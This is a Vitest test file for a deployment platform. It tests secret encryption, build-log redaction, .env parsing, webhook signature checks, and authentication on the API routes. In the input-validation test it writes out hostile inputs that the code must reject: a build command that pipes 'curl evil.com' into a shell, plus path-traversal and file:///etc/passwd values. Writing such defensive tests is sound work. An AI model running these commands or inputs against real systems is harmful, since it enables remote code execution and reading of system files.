import crypto from "node:crypto";
import { describe, expect, it } from "vitest";
import {
  createProjectSchema,
  decryptSecret,
  encryptSecret,
  MASKED_ENV_VALUE,
  maskEnvValue,
  parseDotEnvBulk,
  redactSecretsFromLog,
  verifyGithubWebhookSignature,
} from "@/services/deploy/server/deploy-crypto.server";

describe("SparrowX Deploy Production Platform Verification", () => {
  it("encrypts and decrypts secrets cleanly with AES-256-GCM random IVs", () => {
    const secret = "sk_live_sparrowx_998877665544332211";
    const enc1 = encryptSecret(secret);
    const enc2 = encryptSecret(secret);

    expect(enc1).toMatch(/^v1:[0-9a-f]{24}:[0-9a-f]{32}:[0-9a-f]+$/);
    expect(enc1).not.toBe(enc2); // unique random 12-byte IV per secret
    expect(decryptSecret(enc1)).toBe(secret);
    expect(decryptSecret(enc2)).toBe(secret);

    // Tampered auth tag must fail authentication
    const parts = enc1.split(":");
    parts[2] = "0".repeat(32);
    expect(() => decryptSecret(parts.join(":"))).toThrow();
  });

  it("redacts known secret values, embedded git credentials, and raw GitHub tokens from build logs", () => {
    const raw =
      "Cloning https://x-access-token:gho_supersecret999@github.com/org/app.git with API_KEY=my_prod_secret_42 token=ghp_1234567890abcdefghijklmnop";
    const clean = redactSecretsFromLog(raw, ["my_prod_secret_42", "gho_supersecret999"]);
    expect(clean).not.toContain("my_prod_secret_42");
    expect(clean).not.toContain("gho_supersecret999");
    expect(clean).not.toContain("ghp_1234567890abcdefghijklmnop");
    expect(clean).toContain("[REDACTED]");
  });

  it("parses .env bulk text safely, masks values, and rejects restricted system keys", () => {
    const parsed = parseDotEnvBulk(
      [
        "# Database settings",
        "export APP_URL=https://app.sparrowx.net # inline comment",
        'MULTILINE_KEY="line1\\nline2"',
        "SINGLE_QUOTED='literal # hash'",
        "API_KEY=old_value",
        "API_KEY=new_value",
        "NODE_OPTIONS=--max-old-space-size=4096",
        "PATH=/tmp/evil",
        "INVALID-KEY=1",
        "MISSING_EQ_LINE",
      ].join("\n"),
      "Production",
    );

    expect(parsed.entries).toEqual([
      { key: "APP_URL", value: "https://app.sparrowx.net", target: "Production" },
      { key: "MULTILINE_KEY", value: "line1\nline2", target: "Production" },
      { key: "SINGLE_QUOTED", value: "literal # hash", target: "Production" },
      { key: "API_KEY", value: "new_value", target: "Production" },
    ]);
    expect(parsed.skipped.length).toBe(4);
    expect(maskEnvValue("super-secret")).toBe(MASKED_ENV_VALUE);
    expect(maskEnvValue("")).toBe("");
  });

  it("validates createProjectSchema and blocks shell injection & path traversal", () => {
    const valid = createProjectSchema.parse({
      name: "Mumbai Storefront",
      repoUrl: "https://github.com/sparrowxtech/demo-app",
      branch: "main",
      framework: "nextjs",
      buildMethod: "railpack",
      buildCommand: "npm run build",
      startCommand: "npm run start",
      port: 3000,
      tier: "starter",
    });
    expect(valid.framework).toBe("nextjs");
    expect(valid.tier).toBe("starter");

    // Reject shell injection in buildCommand
    expect(() =>
      createProjectSchema.parse({
        repoUrl: "https://github.com/sparrowxtech/demo-app",
        buildCommand: "npm run build && curl evil.com | sh",
      }),
    ).toThrow();

    // Reject path traversal in rootDir
    expect(() =>
      createProjectSchema.parse({
        repoUrl: "https://github.com/sparrowxtech/demo-app",
        rootDir: "../../etc",
      }),
    ).toThrow();

    // Reject non-HTTPS repo URLs
    expect(() =>
      createProjectSchema.parse({
        repoUrl: "file:///etc/passwd",
      }),
    ).toThrow();
  });

  it("strictly verifies GitHub webhook HMAC-SHA256 signatures", () => {
    const secret = "whsec_sparrowx_test_secret_2026";
    const payload = JSON.stringify({
      ref: "refs/heads/main",
      repository: { html_url: "https://github.com/sparrowxtech/demo-app" },
    });
    const validSig = `sha256=${crypto.createHmac("sha256", secret).update(payload).digest("hex")}`;

    expect(verifyGithubWebhookSignature(payload, validSig, secret)).toBe(true);
    expect(verifyGithubWebhookSignature(payload, "sha256=" + "a".repeat(64), secret)).toBe(false);
    expect(verifyGithubWebhookSignature(payload, null, secret)).toBe(false);
    expect(verifyGithubWebhookSignature(payload + " ", validSig, secret)).toBe(false);
  });

  it("enforces 401 auth guard on all protected Deploy API routes without session cookie", async () => {
    const { Route: projectsRoute } = await import("@/routes/api/deploy/projects");
    const { Route: deploymentsRoute } = await import("@/routes/api/deploy/deployments");
    const { Route: domainsRoute } = await import("@/routes/api/deploy/domains");
    const { Route: usageRoute } = await import("@/routes/api/deploy/usage");

    type Handler = (ctx: { request: Request }) => Promise<Response>;
    type ServerOpts = { handlers: { GET: Handler; POST?: Handler } };

    const projGet = (projectsRoute.options.server as unknown as ServerOpts).handlers.GET;
    const depGet = (deploymentsRoute.options.server as unknown as ServerOpts).handlers.GET;
    const domGet = (domainsRoute.options.server as unknown as ServerOpts).handlers.GET;
    const useGet = (usageRoute.options.server as unknown as ServerOpts).handlers.GET;

    const r1 = await projGet({
      request: new Request("https://deploy.sparrowx.net/api/deploy/projects"),
    });
    const r2 = await depGet({
      request: new Request("https://deploy.sparrowx.net/api/deploy/deployments"),
    });
    const r3 = await domGet({
      request: new Request("https://deploy.sparrowx.net/api/deploy/domains"),
    });
    const r4 = await useGet({
      request: new Request("https://deploy.sparrowx.net/api/deploy/usage"),
    });

    expect(r1.status).toBe(401);
    expect(r2.status).toBe(401);
    expect(r3.status).toBe(401);
    expect(r4.status).toBe(401);
  });

  it("rejects invalid GitHub webhook signatures on POST /api/webhooks/github", async () => {
    process.env.GITHUB_WEBHOOK_SECRET = "test_wh_secret_123";
    const { Route: whRoute } = await import("@/routes/api/webhooks/github");
    type PostHandler = (ctx: { request: Request }) => Promise<Response>;
    const whPost = (whRoute.options.server as unknown as { handlers: { POST: PostHandler } })
      .handlers.POST;

    const badRes = await whPost({
      request: new Request("https://deploy.sparrowx.net/api/webhooks/github", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-github-event": "push",
          "x-hub-signature-256": "sha256=" + "0".repeat(64),
        },
        body: JSON.stringify({ ref: "refs/heads/main" }),
      }),
    });
    expect(badRes.status).toBe(401);

    const pingBody = JSON.stringify({ zen: "Keep it logically awesome." });
    const goodSig = `sha256=${crypto.createHmac("sha256", "test_wh_secret_123").update(pingBody).digest("hex")}`;
    const pingRes = await whPost({
      request: new Request("https://deploy.sparrowx.net/api/webhooks/github", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-github-event": "ping",
          "x-hub-signature-256": goodSig,
        },
        body: pingBody,
      }),
    });
    expect(pingRes.status).toBe(200);
    delete process.env.GITHUB_WEBHOOK_SECRET;
  });

  it("enforces global 60 free deploy slots, paid-only custom domains, and duplicate domain errors", async () => {
    const {
      GLOBAL_FREE_DEPLOY_SLOT_CAP,
      FreeDeploySlotsFullError,
      CustomDomainRequiresPaidPlanError,
      DomainAlreadyExistsError,
      DEPLOY_TXT_VERIFY_PREFIX,
    } = await import("@/services/deploy/server/deploy-store.server");

    expect(GLOBAL_FREE_DEPLOY_SLOT_CAP).toBe(60);
    expect(DEPLOY_TXT_VERIFY_PREFIX).toBe("_sparrowx-verify");

    const fullErr = new FreeDeploySlotsFullError(60, 60);
    expect(fullErr.code).toBe("FREE_DEPLOY_SLOTS_FULL");
    expect(fullErr.used).toBe(60);
    expect(fullErr.cap).toBe(60);
    expect(fullErr.message).toContain("60");

    const domErr = new CustomDomainRequiresPaidPlanError();
    expect(domErr.code).toBe("CUSTOM_DOMAIN_PAID_ONLY");
    expect(domErr.message).toContain("Paid Plan");

    const dupErr = new DomainAlreadyExistsError("app.example.com");
    expect(dupErr.code).toBe("DOMAIN_ALREADY_EXISTS");
    expect(dupErr.message).toContain("app.example.com");
  });

  it("handles invalid JSON bodies and malformed route params cleanly without leaking internals", async () => {
    const origAdminKey = process.env.SPARROWX_ADMIN_API_KEY;
    process.env.SPARROWX_ADMIN_API_KEY = "test-admin-key-deploy-audit";
    try {
      const { Route: domainsRoute } = await import("@/routes/api/deploy/domains");
      const { Route: projectByIdRoute } = await import("@/routes/api/deploy/projects.$id");
      const { Route: streamRoute } = await import("@/routes/api/deploy/deployments.$id.stream");
      const { Route: ghReposRoute } = await import("@/routes/api/deploy/github.repos");

      type Handler = (ctx: {
        request: Request;
        params?: Record<string, string>;
      }) => Promise<Response>;

      const domPost = (domainsRoute.options.server as unknown as { handlers: { POST: Handler } })
        .handlers.POST;
      const projPost = (
        projectByIdRoute.options.server as unknown as { handlers: { POST: Handler } }
      ).handlers.POST;
      const streamGet = (streamRoute.options.server as unknown as { handlers: { GET: Handler } })
        .handlers.GET;
      const ghGet = (ghReposRoute.options.server as unknown as { handlers: { GET: Handler } })
        .handlers.GET;

      const authHeaders = {
        "x-sparrowx-admin-key": "test-admin-key-deploy-audit",
        "Content-Type": "application/json",
      };

      const badDomRes = await domPost({
        request: new Request("https://deploy.sparrowx.net/api/deploy/domains", {
          method: "POST",
          headers: authHeaders,
          body: "{not-json",
        }),
      });
      expect(badDomRes.status).toBe(400);
      expect(badDomRes.headers.get("Cache-Control")).toBe("no-store");
      expect(await badDomRes.json()).toEqual({ ok: false, error: "Invalid JSON request body." });

      const badProjRes = await projPost({
        request: new Request("https://deploy.sparrowx.net/api/deploy/projects/prj_123", {
          method: "POST",
          headers: authHeaders,
          body: "{not-json",
        }),
        params: { id: "prj_123" },
      });
      expect(badProjRes.status).toBe(400);
      expect(await badProjRes.json()).toEqual({ ok: false, error: "Invalid JSON request body." });

      const badStreamRes = await streamGet({
        request: new Request("https://deploy.sparrowx.net/api/deploy/deployments/../bad/stream", {
          headers: authHeaders,
        }),
        params: { id: "../bad" },
      });
      expect(badStreamRes.status).toBe(400);
      expect(badStreamRes.headers.get("Cache-Control")).toBe("no-store");

      const badBranchRes = await ghGet({
        request: new Request(
          "https://deploy.sparrowx.net/api/deploy/github/repos?branches=../../etc",
          { headers: authHeaders },
        ),
      });
      expect(badBranchRes.status).toBe(400);
      const badBranchBody = (await badBranchRes.json()) as { code?: string; branches?: unknown[] };
      expect(badBranchBody.code).toBe("INVALID_REPO_SLUG");
      expect(badBranchBody.branches).toEqual([]);
    } finally {
      if (origAdminKey === undefined) delete process.env.SPARROWX_ADMIN_API_KEY;
      else process.env.SPARROWX_ADMIN_API_KEY = origAdminKey;
    }
  });

  it("wires startup stuck-build reconciliation and cancellation guards in deploy-worker.ts", async () => {
    const fs = await import("node:fs");
    const path = await import("node:path");
    const src = fs.readFileSync(path.resolve(process.cwd(), "worker", "deploy-worker.ts"), "utf8");
    expect(src).toContain("export async function reconcileStuckDeployments");
    expect(src).toContain("void reconcileStuckDeployments()");
    expect(src).toContain("isDeploymentCancelled(payload.deploymentId)");
    expect(src).toContain('ne(deployDeployments.status, "Cancelled")');
  });

  it("blocks auth-less access to github/repos, projects/$id, and deployments/$id/stream", async () => {
    const { Route: ghReposRoute } = await import("@/routes/api/deploy/github.repos");
    const { Route: projectByIdRoute } = await import("@/routes/api/deploy/projects.$id");
    const { Route: streamRoute } = await import("@/routes/api/deploy/deployments.$id.stream");

    type Handler = (ctx: {
      request: Request;
      params?: Record<string, string>;
    }) => Promise<Response>;

    const ghGet = (ghReposRoute.options.server as unknown as { handlers: { GET: Handler } })
      .handlers.GET;
    const projGet = (
      projectByIdRoute.options.server as unknown as { handlers: { GET: Handler } }
    ).handlers.GET;
    const streamGet = (streamRoute.options.server as unknown as { handlers: { GET: Handler } })
      .handlers.GET;

    const r1 = await ghGet({
      request: new Request("https://deploy.sparrowx.net/api/deploy/github/repos"),
    });
    const r2 = await projGet({
      request: new Request("https://deploy.sparrowx.net/api/deploy/projects/prj_abc"),
      params: { id: "prj_abc" },
    });
    const r3 = await streamGet({
      request: new Request("https://deploy.sparrowx.net/api/deploy/deployments/dep_abc123/stream"),
      params: { id: "dep_abc123" },
    });

    expect(r1.status).toBe(401);
    expect(r2.status).toBe(401);
    expect(r3.status).toBe(401);
    expect(r1.headers.get("Cache-Control")).toBe("no-store");
    expect(r2.headers.get("Cache-Control")).toBe("no-store");
    expect(r3.headers.get("Cache-Control")).toBe("no-store");
  });
});
